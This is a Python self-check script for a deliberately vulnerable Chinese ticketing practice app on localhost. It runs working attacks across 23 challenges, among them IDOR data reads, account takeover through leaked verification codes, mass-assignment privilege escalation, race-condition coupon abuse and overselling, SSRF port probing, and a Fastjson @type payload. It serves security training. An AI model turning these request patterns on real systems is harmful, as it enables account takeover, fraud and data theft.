#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
巨麦票务靶场 —— 全关卡自检脚本

覆盖挑战 1 ~ 23，自动登录、自动判定，跑完打印统计表，
最后调用 /api/system/init-db（挑战 18 本身即该接口）把数据恢复成初始状态。

前置条件：
    1. 应用已启动：http://localhost:8081
    2. 已安装 requests（pip install requests）

用法：
    python selfcheck.py

注意：
    - 脚本会写入测试数据（新增订单、改库存、改用户资料等），结束后统一重置；
    - 挑战 18 / 初始化接口会 DROP 重建表，5 万条票由后台异步补齐，脚本会轮询等待。
"""

import json
import re
import threading
import time

import requests

# ---------------------------------------------------------------- 配置
BASE = "http://localhost:8081"

ADMIN = {"username": "admin", "password": "admin123"}
USER1 = {"username": "user1", "password": "123456"}
USER2 = {"username": "user2", "password": "123456"}
TEMP_USER = {"username": "selfcheck01", "password": "123456", "phone": "13800009999"}

ADMIN_PHONE = "13800138000"
USER1_PHONE = "13911112222"

SEED_TICKET_TOTAL = 50000      # 初始化后 ticket 总量
WAIT_SEED_SECONDS = 180        # 等待后台补数据的上限

# 并发关卡参数
CONCURRENCY = 10

RESULTS = []                   # [{no, title, ok, cost, detail}]


# ---------------------------------------------------------------- 基础工具
def req(method, path, token=None, **kwargs):
    """发请求；每次新建会话，避免登录 cookie 污染匿名场景。"""
    headers = kwargs.pop("headers", {}) or {}
    if token:
        headers["satoken"] = token
    kwargs.setdefault("timeout", 30)
    with requests.Session() as s:
        s.trust_env = False
        return s.request(method, BASE + path, headers=headers, **kwargs)


def body(resp):
    return (resp.text or "").strip()


def as_json(resp):
    try:
        return resp.json()
    except Exception:
        return None


def login(username, password, login_type=None, code=None):
    """登录并返回 token，失败返回 None。"""
    payload = {"username": username, "password": password}
    if login_type:
        payload["type"] = login_type
    if code is not None:
        payload["code"] = code
    text = body(req("POST", "/api/user/login", json=payload))
    matched = re.search(r"Token:\s*(\S+)", text)
    return matched.group(1) if matched else None


def send_code(phone):
    return body(req("POST", "/api/verify-code/send", params={"phone": phone}))


def latest_code(phone):
    """从验证码泄露接口取该手机号最新一条验证码。"""
    data = as_json(req("GET", "/api/verify-code/view")) or []
    for item in data:
        if item.get("phone") == phone and item.get("code"):
            return str(item["code"])
    return None


def detail_of(ticket_id, token=None):
    return as_json(req("GET", f"/api/ticket/detail/{ticket_id}", token)) or {}


def record(no, title, ok, detail, cost):
    RESULTS.append({"no": no, "title": title, "ok": ok, "detail": detail, "cost": cost})
    print(f"[{'通过' if ok else '失败'}] 挑战 {no:<2} {title}（{cost:.2f}s）  {detail}")


# ---------------------------------------------------------------- 挑战 1~23
def check_01(ctx):
    data = as_json(req("GET", "/api/user/1", ctx["tk1"])) or {}
    ok = data.get("username") == "admin" and bool(data.get("password"))
    return ok, f"user1 读取 id=1，返回 username={data.get('username')}、password={data.get('password')}"


def check_02(ctx):
    data = as_json(req("GET", "/api/order/1", ctx["tk2"])) or {}
    ok = data.get("userId") == 1 and data.get("userId") != ctx["uid2"]
    return ok, f"user2(id={ctx['uid2']}) 读到订单 1，userId={data.get('userId')}，票名={data.get('ticketName')}"


def check_03(ctx):
    data = as_json(req("GET", "/api/logistics/1", ctx["tk2"])) or {}
    ok = data.get("orderId") == 1
    return ok, f"user2 读到物流 1，orderId={data.get('orderId')}，运单号={data.get('waybillNo')}"


def check_04(ctx):
    send_code(ADMIN_PHONE)
    code = latest_code(ADMIN_PHONE)
    if not code:
        return False, "未从 /api/verify-code/view 取到验证码"
    token = login(ADMIN_PHONE, "", login_type="sms", code=code)
    if not token:
        return False, f"验证码 {code} 短信登录失败"
    me = as_json(req("GET", "/api/user/me", token)) or {}
    ok = me.get("username") == "admin" and me.get("role") == "admin"
    return ok, f"验证码 {code} 直接登录成 {me.get('username')}({me.get('role')})"


def check_05(ctx):
    failures = 0
    for i in range(10):
        text = body(req("POST", "/api/user/login",
                        json={"username": "user1", "password": f"wrong{i}"}))
        if "错误" in text:
            failures += 1
    token = login(**USER1)
    ok = failures == 10 and bool(token)
    return ok, f"连续 {failures} 次错误密码后仍可正常登录（无限速、无锁定）"


def check_06(ctx):
    if not send_code(USER1_PHONE):
        return False, "验证码发送失败"
    code = latest_code(USER1_PHONE)
    if not code:
        return False, "未取到 user1 的验证码"
    text = body(req("POST", "/api/user/reset-password",
                    json={"phone": USER1_PHONE, "code": code, "newPassword": "jumai888"}))
    if "重置成功" not in text:
        return False, f"重置密码返回：{text}"
    token = login("user1", "jumai888")
    ok = bool(token)
    return ok, f"用泄露的验证码 {code} 把 user1 密码改成 jumai888，新密码可登录"


def check_07(ctx):
    text = body(req("PUT", "/api/user/profile", ctx["tk1"],
                    json={"balance": 888888.88, "role": "admin"}))
    me = as_json(req("GET", "/api/user/me", ctx["tk1"])) or {}
    ok = "成功" in text and float(me.get("balance") or 0) == 888888.88 and me.get("role") == "admin"
    # 还原成普通用户，避免影响后续关卡
    req("PUT", "/api/user/profile", ctx["tk1"],
        json={"balance": 1000.00, "role": "user", "points": 100})
    return ok, f"PUT /api/user/profile 改余额与角色，/api/user/me 返回 balance={me.get('balance')}、role={me.get('role')}"


def check_08(ctx):
    text = body(req("POST", "/api/user/update", ctx["tk1"],
                    json={"id": 3, "balance": 1, "role": "admin"}))
    other = as_json(req("GET", "/api/user/3", ctx["tk1"])) or {}
    ok = "成功" in text and other.get("role") == "admin" and float(other.get("balance") or 0) == 1
    return ok, f"普通用户调用 /api/user/update 把 user2 改成 role={other.get('role')}、balance={other.get('balance')}"


def check_09(ctx):
    start = time.time()
    data = as_json(req("GET", "/api/ticket/list", params={"page": 1, "size": 10000}, token=ctx["tk1"])) or {}
    records = data.get("records") or []
    ok = len(records) == 10000
    return ok, f"size=10000 一次性返回 {len(records)} 条记录（{time.time() - start:.1f}s）"


def check_10(ctx):
    token = ctx["tk_tmp"] or ctx["tk1"]
    hit, blocked, cost_list = 0, 0, []
    for _ in range(20):
        t0 = time.time()
        resp = req("POST", "/api/ticket/seckill/15", token)
        cost_list.append(time.time() - t0)
        text = body(resp)
        if "秒杀成功" in text:
            hit += 1
        if resp.status_code == 429 or "频繁" in text or "限流" in text or "稍后" in text:
            blocked += 1
    ok = blocked == 0 and hit >= 1
    return ok, (f"连发 20 次秒杀请求，成功 {hit} 次，限流拦截 {blocked} 次，"
                f"平均 {sum(cost_list) / len(cost_list) * 1000:.0f}ms")


def check_11(ctx):
    name = "自检临时演出-可删除"
    text = body(req("POST", "/api/ticket/save", ctx["tk1"],
                    json={"name": name, "category": "话剧", "price": 1, "stock": 1}))
    if "保存成功" not in text:
        return False, f"普通用户新增演出失败：{text}"
    data = as_json(req("GET", "/api/ticket/list",
                       params={"page": 1, "size": 5, "keyword": name})) or {}
    records = data.get("records") or []
    if not records:
        return False, "新增成功但查不到记录"
    ticket_id = records[0].get("id")
    deleted = body(req("DELETE", f"/api/ticket/delete/{ticket_id}", ctx["tk1"]))
    gone = not detail_of(ticket_id).get("id")
    ok = "删除成功" in deleted and gone
    return ok, f"普通用户新增票 id={ticket_id} 并删除成功（详情已查不到）"


def check_12(ctx):
    data = as_json(req("GET", "/api/user/list", params={"page": 1, "size": 3}, token=ctx["tk1"])) or {}
    records = data.get("records") or []
    leak = bool(records) and "password" in records[0]
    status_text = body(req("POST", "/api/admin/order/update-status", ctx["tk1"],
                           params={"orderId": 2, "status": "completed"}))
    ok = leak and data.get("total", 0) >= 100 and "成功" in status_text
    return ok, (f"普通用户拿到用户总数 {data.get('total')} 且含明文密码；"
                f"改订单状态返回：{status_text}")


def check_13(ctx):
    token = ctx["tk_tmp"] or ctx["tk1"]
    hits = []
    lock = threading.Lock()

    def worker():
        text = body(req("POST", "/api/coupon/receive", token, params={"couponId": 1}))
        with lock:
            hits.append(text)

    threads = [threading.Thread(target=worker) for _ in range(CONCURRENCY)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    success = len([x for x in hits if "领取成功" in x])
    mine = as_json(req("GET", "/api/user/coupon/my", token)) or []
    same = len([c for c in mine if c.get("couponId") == 1])
    ok = success >= 2 and same >= 2
    return ok, f"{CONCURRENCY} 并发领券 1，成功 {success} 次，我的券里同券 {same} 张"


def check_14(ctx):
    text = body(req("POST", "/api/ticket/save", ctx["tk1"],
                    json={"id": 6, "name": "刘慈欣同名科幻小说改编——话剧《白垩纪往事》",
                          "category": "话剧", "price": 100, "stock": 1}))
    if "保存成功" not in text:
        return False, f"把票 6 库存改成 1 失败：{text}"
    hits = []
    lock = threading.Lock()

    def worker():
        t = body(req("POST", "/api/checkout", ctx["tk1"], params={"ticketId": 6}))
        with lock:
            hits.append(t)

    threads = [threading.Thread(target=worker) for _ in range(CONCURRENCY)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    success = len([x for x in hits if "下单成功" in x])
    stock = detail_of(6).get("stock")
    ok = success > 1 and stock == 0
    return ok, f"库存 1 的票 6 被 {CONCURRENCY} 并发结算，成功下单 {success} 单，最终库存 {stock}"


def check_15(ctx):
    before = as_json(req("GET", "/api/user/me", ctx["tk1"])) or {}
    for _ in range(5):
        req("POST", "/api/user/checkin", ctx["tk1"])
    after = as_json(req("GET", "/api/user/me", ctx["tk1"])) or {}
    gained = (after.get("points") or 0) - (before.get("points") or 0)
    ok = gained == 50
    return ok, f"连刷 5 次签到，积分 {before.get('points')} → {after.get('points')}（+{gained}）"


def check_16(ctx):
    internal = body(req("POST", "/api/ticket/image-upload", ctx["tk1"],
                        params={"imageUrl": f"{BASE}/api/ticket/categories"}))
    probe = body(req("POST", "/api/ticket/image-upload", ctx["tk1"],
                     params={"imageUrl": "http://127.0.0.1:3306/"}))
    ok = "图片上传成功" in internal
    return ok, f"内网地址回显：{internal}；端口探测回显：{probe}"


def check_17(ctx):
    resp = req("GET", "/v3/api-docs")
    data = as_json(resp) or {}
    paths = list((data.get("paths") or {}).keys())
    ok = resp.status_code == 200 and any("/api/user" in p for p in paths)
    ctx["doc_paths"] = paths
    return ok, f"匿名访问 /v3/api-docs 返回 {resp.status_code}，共 {len(paths)} 个 path"


def check_19(ctx):
    resp = req("GET", "/api/order/abc", ctx["tk1"])
    text = body(resp)
    ok = resp.status_code == 500 and ("NumberFormatException" in text or "Failed to convert" in text)
    return ok, f"GET /api/order/abc 返回 {resp.status_code}，报错含堆栈信息：{text[:90]}"


def check_20(ctx):
    v1 = as_json(req("GET", "/api/v1/order/list", ctx["tk1"],
                     params={"page": 1, "size": 1})) or {}
    v2 = as_json(req("GET", "/api/v2/order/list", ctx["tk1"],
                     params={"page": 1, "size": 1})) or {}
    v1_total, v2_total = v1.get("total", 0), v2.get("total", 0)
    ok = v1_total > v2_total > 0
    return ok, f"user1 调 v1 返回 {v1_total} 单（全量），v2 只返回 {v2_total} 单"


def check_21(ctx):
    fix = body(req("GET", "/api/system/fix-orders-pay-time", ctx["tk1"]))
    mock = body(req("GET", "/api/support/mock-logistics", ctx["tk1"], params={"orderId": 1}))
    search = as_json(req("GET", "/api/user/search", ctx["tk1"], params={"username": "user"})) or []
    ok = "pay_time" in fix and "orderId" in mock and len(search) > 0
    return ok, f"fix-orders-pay-time：{fix}；mock-logistics：{mock[:60]}；user/search 命中 {len(search)} 条"


def check_22(ctx):
    paths = ctx.get("doc_paths") or []
    has_v1 = "/api/v1/order/list" in paths
    has_admin_coupon = "/api/admin/coupon/list" in paths
    has_system = any(p.startswith("/api/system") for p in paths)
    ok = has_v1 and has_admin_coupon
    return ok, (f"文档内残留 v1 订单接口={has_v1}、管理员券接口={has_admin_coupon}、"
                f"/api/system 接口={has_system}")


def check_23(ctx):
    payload = '{"@type":"java.net.InetAddress","val":"127.0.0.1"}'
    text = body(req("POST", "/api/logistics/update", ctx["tk1"],
                    data=payload, headers={"Content-Type": "application/json"}))
    ok = "更新成功" in text
    return ok, f"提交含 @type 的 JSON，服务端未拦截：{text}"


def check_18(ctx):
    """匿名重置数据库：本关本身即最终的数据恢复动作。"""
    global RESULTS
    start = time.time()
    resp = req("GET", "/api/system/init-db")
    text = body(resp)
    ok = resp.status_code == 200 and "数据库初始化成功" in text
    detail = f"匿名 GET /api/system/init-db 返回 {resp.status_code}，页面含“数据库初始化成功”"
    if ok:
        waited = wait_for_seed()
        detail += f"；{waited}"
    record(18, "匿名重置数据库（脚本末尾执行，兼作数据还原）", ok, detail, time.time() - start)


# ---------------------------------------------------------------- 数据恢复
def wait_for_seed():
    """初始化后等待后台把 ticket 补到 5 万条：总数连续两次不变才算补完。"""
    begin = time.time()
    total = last = 0
    while time.time() - begin < WAIT_SEED_SECONDS:
        data = as_json(req("GET", "/api/ticket/list", params={"page": 1, "size": 1})) or {}
        total = data.get("total", 0)
        if total >= SEED_TICKET_TOTAL and total == last:
            break
        last = total
        time.sleep(2)
    cost = time.time() - begin
    return f"等待 {cost:.0f}s 后 ticket 总数 {total}"


# ---------------------------------------------------------------- 准备与调度
CHALLENGES = {
    1: ("BOLA 越权读取他人用户信息", check_01),
    2: ("BOLA 越权读取他人订单", check_02),
    3: ("BOLA 越权读取他人物流", check_03),
    4: ("验证码泄露导致任意手机号登录", check_04),
    5: ("登录无限速无锁定（日志泄露）", check_05),
    6: ("验证码重置他人密码", check_06),
    7: ("批量赋值改自己的余额和角色", check_07),
    8: ("批量赋值改他人账号", check_08),
    9: ("分页参数无上限拉全量数据", check_09),
    10: ("秒杀接口无限流", check_10),
    11: ("功能级授权失效（普通用户增删票）", check_11),
    12: ("管理员接口无角色校验", check_12),
    13: ("并发重复领券", check_13),
    14: ("并发结算超卖", check_14),
    15: ("签到积分无限刷", check_15),
    16: ("图片上传 SSRF", check_16),
    17: ("Swagger 文档未授权", check_17),
    18: ("匿名重置数据库（末尾执行）", check_18),
    19: ("错误信息泄露堆栈", check_19),
    20: ("v1 旧接口拉全量订单", check_20),
    21: ("调试接口在线", check_21),
    22: ("Swagger 资产对比（僵尸/影子 API）", check_22),
    23: ("Fastjson autoType 反序列化入口", check_23),
}


def prepare():
    """连通性检查 + 预登录（挑战 6 会改 user1 密码，先把 token 拿齐）。"""
    try:
        resp = req("GET", "/api/ticket/categories")
    except Exception as exc:
        print(f"无法连接 {BASE}：{exc}")
        print("请先启动应用（java -jar 或 IDEA 运行），再执行本脚本。")
        raise SystemExit(2)
    if resp.status_code != 200:
        print(f"服务未就绪：/api/ticket/categories 返回 {resp.status_code}")
        raise SystemExit(2)

    ctx = {}
    ctx["tk1"] = login(**USER1)
    ctx["tk2"] = login(**USER2) or login(USER2["username"], "654321")
    if not ctx["tk1"] or not ctx["tk2"]:
        print("基础账号登录失败，请确认数据库为初始状态（可先手动访问 /api/system/init-db）")
        raise SystemExit(2)

    me2 = as_json(req("GET", "/api/user/me", ctx["tk2"])) or {}
    ctx["uid2"] = me2.get("id")

    # 临时账号：给并发领券、秒杀用，避免污染 user1/user2 的券和秒杀记录
    ctx["tk_tmp"] = None
    send_code(TEMP_USER["phone"])
    code = latest_code(TEMP_USER["phone"])
    if code:
        req("POST", "/api/user/register", json={
            "username": TEMP_USER["username"], "password": TEMP_USER["password"],
            "phone": TEMP_USER["phone"], "code": code})
        ctx["tk_tmp"] = login(TEMP_USER["username"], TEMP_USER["password"])

    print(f"已登录：user1、user2(id={ctx['uid2']})、临时账号={'成功' if ctx['tk_tmp'] else '未启用'}")
    return ctx


def main():
    print(f"靶场自检开始：{BASE}")
    print(f"开始时间：{time.strftime('%Y-%m-%d %H:%M:%S')}\n")

    ctx = prepare()

    # 1~17 正常顺序，19~23 次之，18（重置）放到最后兼作数据还原
    order = list(range(1, 18)) + list(range(19, 24))
    for no in order:
        title, func = CHALLENGES[no]
        start = time.time()
        try:
            ok, detail = func(ctx)
        except Exception as exc:
            ok, detail = False, f"执行异常：{exc}"
        record(no, title, ok, detail, time.time() - start)

    title, _ = CHALLENGES[18]
    start = time.time()
    try:
        check_18(ctx)
    except Exception as exc:
        record(18, title, False, f"执行异常：{exc}", time.time() - start)

    # ---------------- 统计
    RESULTS.sort(key=lambda x: x["no"])
    passed = [r for r in RESULTS if r["ok"]]
    total_cost = sum(r["cost"] for r in RESULTS)

    print("\n" + "=" * 86)
    print(f"{'关卡':<6}{'结果':<8}{'耗时(s)':<10}说明")
    print("-" * 86)
    for r in RESULTS:
        flag = "通过" if r["ok"] else "失败"
        print(f"{r['no']:<8}{flag:<8}{r['cost']:<10.2f}{r['title']}")
    print("-" * 86)
    print(f"通过 {len(passed)}/{len(RESULTS)}，总耗时 {total_cost:.1f}s，"
          f"数据已调用初始化接口恢复")
    print(f"结束时间：{time.strftime('%Y-%m-%d %H:%M:%S')}")

    failed = [r["no"] for r in RESULTS if not r["ok"]]
    if failed:
        print(f"未通过关卡：{', '.join(str(x) for x in failed)}")
        return 1
    print("全部关卡命中，靶场状态正常。")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
